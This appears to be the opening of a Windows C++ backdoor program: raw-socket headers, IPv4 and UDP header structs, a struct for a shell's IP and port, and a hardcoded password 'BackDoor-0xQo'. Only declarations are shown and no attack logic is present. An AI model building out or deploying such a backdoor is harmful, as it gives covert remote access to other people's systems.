#include <winsock2.h>
#include <ws2tcpip.h>
#include <mstcpip.h>
#include<windows.h>
#include <iostream>
using namespace std;

#pragma comment(lib,"ws2_32.lib")
//IPv4协议首部结构体
typedef struct ip_hdr
{
	unsigned char	h_verlen;		//版本(4bit)首部长度(4bit)
	unsigned char	Tos;		//服务类型
	unsigned short	total_len;	//长度
	unsigned short	Ident;		//标识
	unsigned short	Offset;		//标识(4bit)+片偏移(12bit)
	unsigned char	ttl;		//生存时间
	unsigned char	proto;		//协议类型
	unsigned short	checksum;	//首部校验和
	in_addr			sourceIp;		//源IP地址
	in_addr			destIp;		//目的IP地址
}IP_HEADER;

//UDP协议首部结构体
typedef struct udp_hdr
{
	unsigned short sourcePort;		//源端口
	unsigned short destinationPort;	//目的端口
	unsigned short Length;		//长度
	unsigned short checksum;	//校验和
}UDP_HEADER;

struct SH_ARG
{
	char*	ip;
	char	port[6];
};


const u_int MAXLENGTH =1024;

const char* PWD = "BackDoor-0xQo";